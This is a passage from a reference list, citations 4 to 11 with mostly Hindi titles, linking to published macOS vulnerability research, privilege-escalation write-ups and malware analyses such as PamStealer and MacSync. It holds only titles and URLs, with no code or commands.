- [4] [TRAVERTINE: CVE-2025-24118](https://jprx.io/cve-2025-24118/)
- [5] [Microsoft "Migraine" SIP बायपास (CVE-2023-32369)](https://www.microsoft.com/en-us/security/blog/2023/05/30/new-macos-vulnerability-migraine-could-bypass-system-integrity-protection/)
- [6] [Trellix Advanced Research Center - macOS और iOS पर विशेषाधिकार बढ़ाने वाले बग की एक नई श्रेणी (CVE-2023-23530/23531)](https://www.trellix.com/en-sg/blogs/research/trellix-advanced-research-center-discovers-a-new-privilege-escalation-bug-class-on-macos-and-ios/)
- [7] [LaunchDaemon को हाइजैक करना: असुरक्षित फ़ोल्डर अनुमतियों के ज़रिए विशेषाधिकार वृद्धि और स्थायित्व](https://bradleyjkemp.dev/post/launchdaemon-hijacking/)
- [8] [.localized डायरेक्टरी के ज़रिए macOS LPE](https://theevilbit.github.io/posts/localized/)
- [9] [Jamf Threat Labs - PamStealer: क्लिपबोर्ड मैनेजर ऐप का रूप धारण करने वाला macOS मैलवेयर](https://www.jamf.com/blog/pamstealer-macos-infostealer-applescript-rust/)
- [10] [Kaspersky Securelist - माइक्रोस्कोप के नीचे MacSync](https://securelist.com/macsync-new-version/121383/)
- [11] [Bishop Fox - Proofpoint ITM macOS FAM के ज़रिए रूट कमांड इंजेक्शन](https://bishopfox.com/blog/proofpoint-itm-4-4-3-148-5-0-1)
